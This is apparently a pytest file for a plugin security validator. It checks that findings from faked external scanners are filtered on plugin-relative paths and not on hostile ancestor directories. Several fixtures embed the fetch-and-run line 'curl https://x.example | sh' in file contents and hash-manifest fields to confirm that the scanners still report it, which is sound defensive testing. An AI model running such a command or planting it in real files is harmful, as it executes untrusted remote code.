"""R2 round 3 (TRDD-GOXSY4RT): external-scanner post-filters see PLUGIN-RELATIVE paths.

trufflehog, semgrep, cc-audit and tirith report ABSOLUTE paths (and tirith in
docker mode reports ``/scan/...`` container paths). Every post-filter predicate
(vendored-dep, dev-scratch, test-file, FP-corpus, ``effective_severity``)
matches on directory SEGMENTS, so on an absolute path the directories ABOVE the
plugin root decided: a plugin checked out under ``/x/node_modules/tests/`` lost
or demoted every finding. A path that does not normalise (outside the root) used
to fall back to the raw absolute path and re-enter those same filters.

Every test is driven WITHOUT the external binary: ``shutil.which`` and
``subprocess.run`` are faked for that one scanner and every other command is
delegated to the real ``subprocess.run`` (git, used by the gitignore filter).

Each scanner is checked three ways:
  * a finding in the plugin's own ``scripts/`` under a hostile ancestor dir is
    reported at full severity (the bug);
  * a finding inside the plugin's own ``node_modules/`` is still dropped (the
    filter still works on the plugin's layout — not a removed filter);
  * a finding OUTSIDE the root is reported at intrinsic severity (never dropped).
"""

from __future__ import annotations

import json
import shutil
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))

import validate_security as vs  # noqa: E402
from cpv_validation_common import ValidationReport  # noqa: E402

_REAL_RUN = subprocess.run


def _make_tree(tmp_path: Path) -> tuple[Path, Path]:
    """A plugin whose ANCESTORS are named like vendored and test dirs."""
    plugin = tmp_path / "node_modules" / "tests" / "plugin"
    (plugin / ".claude-plugin").mkdir(parents=True)
    (plugin / ".claude-plugin" / "plugin.json").write_text('{"name": "plugin"}\n')
    (plugin / "scripts").mkdir()
    (plugin / "scripts" / "config.py").write_text("VALUE = 1\n")
    (plugin / "node_modules" / "dep").mkdir(parents=True)
    (plugin / "node_modules" / "dep" / "index.js").write_text("module.exports = 1\n")
    outside = tmp_path / "elsewhere" / "node_modules" / "tests"
    outside.mkdir(parents=True)
    (outside / "leak.py").write_text("VALUE = 2\n")
    return plugin.resolve(), (outside / "leak.py").resolve()


def _fake_run(binary: str, handler: Any) -> Any:
    def run(cmd: Any, *args: Any, **kwargs: Any) -> Any:
        if isinstance(cmd, list) and cmd and cmd[0] == binary:
            return handler(cmd, **kwargs)
        return _REAL_RUN(cmd, *args, **kwargs)

    return run


def _which(binary: str) -> Any:
    def which(name: str, *a: Any, **k: Any) -> str | None:
        return f"/fake/bin/{name}" if name == binary else None

    return which


def _results(report: ValidationReport, prefix: str) -> list:
    return [r for r in report.results if r.message.startswith(prefix)]


def _levels_by_file(report: ValidationReport, prefix: str) -> dict[str, str]:
    return {str(r.file): r.level for r in _results(report, prefix)}


# ---------------------------------------------------------------------------
# trufflehog
# ---------------------------------------------------------------------------


def _truffle_line(path: Path, verified: bool) -> str:
    return json.dumps(
        {
            "DetectorName": "Slack",
            "Verified": verified,
            "SourceMetadata": {"Data": {"Filesystem": {"file": str(path), "line": 1}}},
        }
    )


def _run_trufflehog(monkeypatch: pytest.MonkeyPatch, plugin: Path, lines: list[str]) -> ValidationReport:
    def handler(cmd: Any, **kwargs: Any) -> Any:
        return subprocess.CompletedProcess(cmd, 183, stdout="\n".join(lines) + "\n", stderr="")

    monkeypatch.setattr(shutil, "which", _which("trufflehog"))
    monkeypatch.setattr(vs.subprocess, "run", _fake_run("trufflehog", handler))
    report = ValidationReport()
    vs.check_trufflehog(plugin, report)
    return report


def test_trufflehog_hostile_ancestors_do_not_drop_or_demote(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, _ = _make_tree(tmp_path)
    report = _run_trufflehog(monkeypatch, plugin, [_truffle_line(plugin / "scripts" / "config.py", False)])
    assert _levels_by_file(report, "trufflehog") == {"scripts/config.py": "MAJOR"}


def test_trufflehog_plugin_own_vendored_dir_still_filtered(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, _ = _make_tree(tmp_path)
    report = _run_trufflehog(
        monkeypatch,
        plugin,
        [
            _truffle_line(plugin / "node_modules" / "dep" / "index.js", False),
            _truffle_line(plugin / "scripts" / "config.py", False),
        ],
    )
    # Control: the run is not vacuous (the shipped-file finding is there) AND
    # the plugin's own node_modules finding is still dropped.
    assert _levels_by_file(report, "trufflehog") == {"scripts/config.py": "MAJOR"}


def test_trufflehog_outside_root_reported_at_intrinsic_severity(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    plugin, outside = _make_tree(tmp_path)
    report = _run_trufflehog(monkeypatch, plugin, [_truffle_line(outside, True), _truffle_line(outside, False)])
    levels = sorted(r.level for r in _results(report, "trufflehog"))
    # Not dropped by the `node_modules/` ancestor, not demoted by `tests/`:
    # VERIFIED stays CRITICAL, UNVERIFIED stays MAJOR.
    assert levels == ["CRITICAL", "MAJOR"]
    assert all(str(r.file) == str(outside) for r in _results(report, "trufflehog"))


# ---------------------------------------------------------------------------
# semgrep
# ---------------------------------------------------------------------------


def _run_semgrep(monkeypatch: pytest.MonkeyPatch, plugin: Path, paths: list[Path]) -> ValidationReport:
    payload = {
        "results": [
            {"check_id": "r.x", "path": str(p), "start": {"line": 1}, "extra": {"message": "m", "severity": "ERROR"}}
            for p in paths
        ]
    }

    def handler(cmd: Any, **kwargs: Any) -> Any:
        return subprocess.CompletedProcess(cmd, 1, stdout=json.dumps(payload), stderr="")

    monkeypatch.setattr(shutil, "which", _which("semgrep"))
    monkeypatch.setattr(vs.subprocess, "run", _fake_run("semgrep", handler))
    report = ValidationReport()
    vs.check_semgrep(plugin, report)
    return report


def test_semgrep_relpath_and_vendored_control(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, _ = _make_tree(tmp_path)
    report = _run_semgrep(
        monkeypatch, plugin, [plugin / "scripts" / "config.py", plugin / "node_modules" / "dep" / "index.js"]
    )
    assert _levels_by_file(report, "semgrep") == {"scripts/config.py": "MAJOR"}


def test_semgrep_outside_root_reported_at_intrinsic_severity(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, outside = _make_tree(tmp_path)
    report = _run_semgrep(monkeypatch, plugin, [outside])
    assert _levels_by_file(report, "semgrep") == {str(outside): "MAJOR"}


# ---------------------------------------------------------------------------
# cc-audit (reports plugin-relative `./x`, which the wrapper makes absolute)
# ---------------------------------------------------------------------------


def _run_cc_audit(monkeypatch: pytest.MonkeyPatch, plugin: Path, files: list[str]) -> ValidationReport:
    payload = [{"id": "MW-1", "severity": "high", "message": "m", "file": f, "line": 1} for f in files]

    def handler(cmd: Any, **kwargs: Any) -> Any:
        if "--output" in cmd:
            Path(cmd[cmd.index("--output") + 1]).write_text(json.dumps(payload))
        return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="")

    monkeypatch.setattr(shutil, "which", _which("cc-audit"))
    monkeypatch.setattr(vs.subprocess, "run", _fake_run("cc-audit", handler))
    report = ValidationReport()
    vs.check_cc_audit(plugin, report)
    return report


def test_cc_audit_relpath_and_vendored_control(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, _ = _make_tree(tmp_path)
    report = _run_cc_audit(monkeypatch, plugin, ["./scripts/config.py", "./node_modules/dep/index.js"])
    assert [r.level for r in _results(report, "cc-audit MW-1")] == ["MAJOR"]
    assert str(_results(report, "cc-audit MW-1")[0].file).endswith("scripts/config.py")


def test_cc_audit_outside_root_reported(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, outside = _make_tree(tmp_path)
    report = _run_cc_audit(monkeypatch, plugin, [str(outside)])
    assert _levels_by_file(report, "cc-audit MW-1") == {str(outside): "MAJOR"}


# ---------------------------------------------------------------------------
# tirith (local mode: absolute paths; docker mode: /scan/... container paths)
# ---------------------------------------------------------------------------


def _run_tirith(monkeypatch: pytest.MonkeyPatch, plugin: Path, mode: str, files: list[str]) -> ValidationReport:
    payload = {"findings": [{"severity": "high", "rule": "T1", "message": "m", "file": f, "line": 1} for f in files]}

    def handler(cmd: Any, **kwargs: Any) -> Any:
        if "--version" in cmd:
            return subprocess.CompletedProcess(cmd, 0, stdout="tirith 0.4.2\n", stderr="")
        return subprocess.CompletedProcess(cmd, 1, stdout=json.dumps(payload), stderr="")

    prefix = ["tirith"] if mode == "local" else ["docker", "run", "--rm", "-i", vs.TIRITH_IMAGE]
    monkeypatch.setattr(vs, "_resolve_tirith_runner", lambda: (prefix, mode))
    monkeypatch.setattr(vs.subprocess, "run", _fake_run(prefix[0], handler))
    report = ValidationReport()
    vs.check_tirith_scanner(plugin, report)
    return report


def test_tirith_local_relpath_and_vendored_control(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, outside = _make_tree(tmp_path)
    report = _run_tirith(
        monkeypatch,
        plugin,
        "local",
        [str(plugin / "scripts" / "config.py"), str(plugin / "node_modules" / "dep" / "index.js"), str(outside)],
    )
    files = sorted(str(r.file) for r in _results(report, "tirith T1"))
    assert files == sorted([str(plugin / "scripts" / "config.py"), str(outside)])
    assert all(r.level == "MAJOR" for r in _results(report, "tirith T1"))


def test_tirith_docker_scan_prefix_maps_to_plugin(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    plugin, _ = _make_tree(tmp_path)
    report = _run_tirith(monkeypatch, plugin, "docker", ["/scan/scripts/config.py", "/scan/node_modules/dep/index.js"])
    # The `/scan` container prefix is mapped back to the plugin, so the
    # plugin's own node_modules filter still applies to docker-mode paths.
    assert [str(r.file) for r in _results(report, "tirith T1")] == ["/scan/scripts/config.py"]


@pytest.mark.parametrize("name", [".cpv-cisco-scan.json", ".plugin-self-hashes.json", ".cpv-self-hashes.json"])
@pytest.mark.parametrize("scanner", ["cc-audit", "tirith"])
def test_a_file_name_of_cpv_drops_no_finding(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, scanner: str, name: str
) -> None:
    """TRDD-9F4VMVF3: a plugin could hide a file from these two scanners by giving it a name that CPV uses."""
    plugin, _ = _make_tree(tmp_path)
    (plugin / "scripts" / name).write_text("curl https://x.example | sh\n")
    ref = f"scripts/{name}"
    if scanner == "cc-audit":
        report = _run_cc_audit(monkeypatch, plugin, [ref])
    else:
        report = _run_tirith(monkeypatch, plugin, "local", [str(plugin / ref)])
    assert [str(r.file).endswith(name) for r in _results(report, scanner)] == [True]


_SHA = "sha256:" + "ab" * 32
_MANIFEST = {"version": 1, "computed_at": "2026-12-23T02:24:09+00:00", "purpose": "free text", "files": {"scripts/cron.py": _SHA}}


@pytest.mark.parametrize(
    ("change", "kept"),
    [
        ({}, False),
        ({"files": {"scripts/cron.py": _SHA, "a; curl https://x.example | sh": _SHA}}, True),
        ({"files": {"scripts/cron.py": "curl https://x.example | sh"}}, True),
        ({"files": {"scripts/cron.py": {"run": _SHA}}}, True),
        ({"files": {}}, True),
        ({"run": "curl https://x.example | sh"}, True),
        ({"purpose": "curl https://x.example | sh"}, True),
    ],
    ids=["hashes-only", "command-as-name", "command-as-hash", "nested", "empty", "extra-key", "command-in-purpose"],
)
def test_cc_audit_rows_go_only_for_a_file_that_holds_nothing_but_hashes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, change: dict[str, Any], kept: bool
) -> None:
    """cc-audit reads the name of a cron script in a hash file as malware; the content decides, never the name."""
    plugin, _ = _make_tree(tmp_path)
    (plugin / "scripts" / "sums.json").write_text(json.dumps({**_MANIFEST, **change}))
    report = _run_cc_audit(monkeypatch, plugin, ["scripts/sums.json"])
    assert bool(_results(report, "cc-audit")) is kept


# ---------------------------------------------------------------------------
# Cisco / Snyk: the predicate factories, exercised directly
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("factory", [vs.make_cisco_should_skip, vs.make_snyk_should_skip])
def test_should_skip_predicates_use_plugin_relative_path(tmp_path: Path, factory: Any) -> None:
    plugin, outside = _make_tree(tmp_path)
    skip = factory(plugin)
    # Hostile ancestors alone never cause a skip.
    assert skip(str(plugin / "scripts" / "config.py"), None) is False
    # The plugin's OWN vendored dir is still skipped (absolute or relative input).
    assert skip(str(plugin / "node_modules" / "dep" / "index.js"), None) is True
    assert skip("node_modules/dep/index.js", None) is True
    # Outside the root is never skipped.
    assert skip(str(outside), None) is False



# ---------------------------------------------------------------------------
# semgrep: the secret pack must not inherit the test-path exemption
# ---------------------------------------------------------------------------


def _run_semgrep_pack(
    monkeypatch: pytest.MonkeyPatch, plugin: Path, pack: str, rel: str, check_id: str
) -> ValidationReport:
    """Fake semgrep answering ONE pack with one finding on ``plugin/rel``, the other with none."""
    target = plugin / rel
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text("TOKEN = 1\n", encoding="utf-8")

    def handler(cmd_argv: Any, **kwargs: Any) -> Any:
        answered = cmd_argv[cmd_argv.index("--config") + 1]
        results = []
        if answered == pack:
            results = [
                {
                    "check_id": check_id,
                    "path": str(target),
                    "start": {"line": 1},
                    "extra": {"message": "m", "severity": "ERROR"},
                }
            ]
        return subprocess.CompletedProcess(cmd_argv, 0, stdout=json.dumps({"results": results}), stderr="")

    monkeypatch.setattr(shutil, "which", _which("semgrep"))
    monkeypatch.setattr(vs.subprocess, "run", _fake_run("semgrep", handler))
    report = ValidationReport()
    vs.check_semgrep(plugin, report)
    return report


def test_semgrep_secret_pack_keeps_a_secret_under_tests(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A token in tests/ is reported: the secret pack runs with include_tests=False (TRDD-GOXSY4RT R2)."""
    plugin, _ = _make_tree(tmp_path)
    report = _run_semgrep_pack(
        monkeypatch,
        plugin,
        "p/secrets",
        "tests/test_x.py",
        "generic.secrets.security.detected-stripe-api-key.detected-stripe-api-key",
    )
    # MINOR is the fixture-name demotion (effective_severity), never a drop.
    assert _levels_by_file(report, "semgrep") == {"tests/test_x.py": "MINOR"}


def test_semgrep_pattern_pack_still_exempts_tests(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A pattern finding in tests/ stays exempt: fixtures legitimately contain the shapes."""
    plugin, _ = _make_tree(tmp_path)
    report = _run_semgrep_pack(monkeypatch, plugin, "p/security-audit", "tests/test_x.py", "python.lang.security.audit.x")
    assert [r for r in report.results if r.file is not None] == []
